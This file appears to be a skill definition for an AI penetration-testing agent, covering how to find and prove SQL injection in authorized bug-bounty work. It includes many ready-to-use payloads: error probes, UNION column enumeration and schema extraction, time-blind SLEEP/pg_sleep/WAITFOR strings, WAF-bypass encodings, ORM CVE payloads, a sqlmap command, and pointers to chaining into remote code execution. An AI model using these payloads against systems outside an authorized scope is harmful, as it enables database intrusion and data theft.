---
name: hunt-sqli
description: "Use when user input (query/body parameters, JSON keys/values, HTTP headers, or ORM filter/sort fields) alters SQL/SOQL query syntax, triggers DBMS errors, causes repeatable boolean/UNION row diffs, or induces multi-sample timing delays."
sources: github, hackerone_public, github_security_advisories, snyk_research, sonarsource_research
report_count: 29
---

# Hunt SQLi — SQL Injection

## Objective
Detect and prove Error-based, Boolean-blind, Time-blind, UNION-based, and ORM raw-fragment SQL Injection (and SOQL/adjacent ORM bypasses) with verifiable database data extraction or reproducible control differentials.

## When To Use
- **Use when:**
  - Endpoints accept search, filter, sort, pagination, ID, or report parameters (`/search?q=`, `/filter?category=`, `/sort?by=`, `/api/v1/items?id=`, `?page=&limit=`) or headers (`User-Agent`, `Referer`, `X-Forwarded-For`).
  - Responses leak DBMS errors (MySQL, PostgreSQL, MSSQL, SQLite, Oracle) or show differential behavior on quote/operator probes.
  - Modern ORMs (Django `QuerySet.values()`, Sequelize, Rails) accept user-controlled column aliases or raw query fragments.
- **Do NOT use when:**
  - Target is a pure MongoDB/CouchDB/Redis NoSQL operator injection surface (`$where`, `$regex`, `$ne`, `$gt`) — use `hunt-nosqli` instead.

## Workflow Steps

### 1. Baseline & Error-Based Probing
1. **Distrust target page hints** (e.g. "no errors shown") — decide technique from live responses.
2. **Baseline:** Record normal status code, body length, and `time_total` (`curl -o /dev/null -s -w "%{time_total}\n"`).
3. **Error probes:** Inject `'`, `''`, `` ` ``, `')`, `"))`, `' OR '1'='1`, `' OR 1=1--`, `" OR 1=1--`, `' OR 1=1#`, `admin'--` across GET, POST, JSON, cookies, and HTTP headers.

### 2. UNION-Based Extraction (Prefer When Rows Are Reflected)
1. **Enumerate column count FIRST (never guess):**
   ```sql
   ' ORDER BY 1-- -   ' ORDER BY 2-- -   ...
   ' UNION SELECT NULL-- -
   ' UNION SELECT NULL,NULL-- -
   ' UNION SELECT NULL,NULL,NULL-- -   (increment up to ~12 until error stops)
   ```
2. **Identify reflected columns:** `' UNION SELECT 1,2,3,4,5-- -`.
3. **Extract schema/version:** `UNION SELECT 1,database(),version(),4,5-- -` or `information_schema.tables` / `sqlite_master`.

### 3. Boolean & Time-Based Blind (Reserve for Non-Reflected Endpoints)
- **Boolean-blind:** Compare `' AND 1=1--` (true) vs `' AND 1=2--` (false) and `1 AND (SELECT COUNT(*) FROM users) > 0--`.
- **Time-blind:**
  - MySQL: `' AND SLEEP(5)--`, `1; SELECT SLEEP(5)--`, `BENCHMARK(10000000,MD5(1))`, `GET_LOCK('a',5)`
  - PostgreSQL: `'; SELECT pg_sleep(5)--`, `1 AND (SELECT 1 FROM pg_sleep(5))--`
  - MSSQL: `'; WAITFOR DELAY '0:0:5'--`
  - SQLite: `' AND (SELECT LIKE('ABCDEFG',UPPER(HEX(RANDOMBLOB(300000000/2)))))==1--`
- **ORM / Modern Variants (2021–2024):**
  - Django `QuerySet.values()` JSONField alias injection (CVE-2024-42005): `Item.objects.values('data__"); ...;--')`.
  - Sequelize raw fragments (GHSA-wrh9-cjv3-2hpw); second-order SOQL; GraphQL resolver blind SQLi.
  - Adjacent NoSQL ORM context (defer full testing to `hunt-nosqli`): Rocket.Chat `getPasswordPolicy` `$regex` (CVE-2021-22911), Mongoose `populate({match: {$where: ...}})` (CVE-2024-53900 / CVE-2025-23061).
- **WAF bypasses:** `SELECT/**/username/**/FROM/**/users`, `%09`/`%0A`, `SeLeCt`, `/*!50000SELECT*/`, `%27` / `%2527`, `' || '1'='1`, `' && '1'='1`, `UNION ALL SELECT`, `Transfer-Encoding: chunked`, header-based injection (`X-Forwarded-For`, `User-Agent`, `Referer`).
- **Source grep:** `grep -r "query\s*+=" src/`, `grep -r "WHERE.*\+" src/`, `grep -rE "db\.query\(.*\+" src/`.

### 4. Automation & Chains
- `sqlmap -u "https://target.com/search?q=test" --dbs --level=3 --risk=2 --batch` (use `--current-db` / `--schema` non-destructively).
- **Chains:** `hunt-rce` (`xp_cmdshell`, `COPY ... FROM PROGRAM`, `INTO OUTFILE`), `hunt-idor` (dump UUIDs), `hunt-auth-bypass` (token/login bypass), `security-arsenal`.

## Verification (System One)
1. **Error-based:** An HTTP 500 or DBMS error alone is insufficient unless paired with 3-way syntax breaker vs. balanced control or extracted metadata (`version()`, `database()`).
2. **UNION / Boolean:** Must show repeatable differential between TRUE control (matching baseline) and FALSE probe, or actual extracted non-sensitive schema/metadata in the response.
3. **Time-based blind:** A single-shot 200ms–5s delta is noise. Require statistical proof (**5 interleaved trials at 0s control vs. 5 trials at >=5s delay** with non-overlapping intervals).
4. **No finding from this skill is reported as confirmed until it also passes the `triage-validation` 7-Question Gate.**

## Boundaries
- **Authorized scope only:** Test only authorized targets and endpoints.
- **Non-destructive extraction:** Never run `DROP`, `DELETE`, `UPDATE`, `INSERT`, `xp_cmdshell` destructive commands, or bulk PII table dumps. Limit proof to `version()`, `database()`, table names, or a single synthetic/test record.

<!-- VULNIX-ADDED: sub-agent mapping -->
## Sub-Agent Mapping
- **recon-agent:** Identifies SQL-backed parameters (`id=`, `sort=`, `search=`, JSON filters, headers) via crawling and `gf sqli`.
- **test-agent:** Tests error-based, UNION-based, boolean-blind, `n >= 10` interleaved time-blind (`SLEEP`/`pg_sleep`/`WAITFOR` with Welch `t > 3`), and OOB DNS SQLi.
- **verification-agent:** Runs this skill's `## Verification (System One)` section, then the `triage-validation` 7-Question Gate, before any finding is confirmed.
- **report-agent:** Not applicable — findings flow to `report-writing` (or `redteam-report-template` / `bugcrowd-reporting`) after `verification-agent` confirms them.

## Example Output
```markdown
## Confirmed Finding: UNION-Based SQL Injection in `/api/v1/items`
- **Type:** SQL Injection (UNION-Based)
- **Endpoint/Target:** `GET https://api.target.local/api/v1/items?category=books`
- **Evidence:** `ORDER BY 4-- -` succeeded while `ORDER BY 5-- -` failed, establishing 4 columns. `' UNION SELECT 1,sqlite_version(),tbl_name,4 FROM sqlite_master-- -` returned SQLite version `3.45.1` and table `items` in the JSON response, while `' AND 1=2-- -` returned empty results.
- **Severity:** Critical (`CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:N` — 9.1)
- **Reproduction steps:**
  1. Send `GET /api/v1/items?category=books` (baseline: 200 OK, 3 items).
  2. Send `GET /api/v1/items?category=books' UNION SELECT 1,sqlite_version(),tbl_name,4 FROM sqlite_master-- -`.
  3. Observe `3.45.1` and schema table names reflected in column 2 and 3 of the response.
```
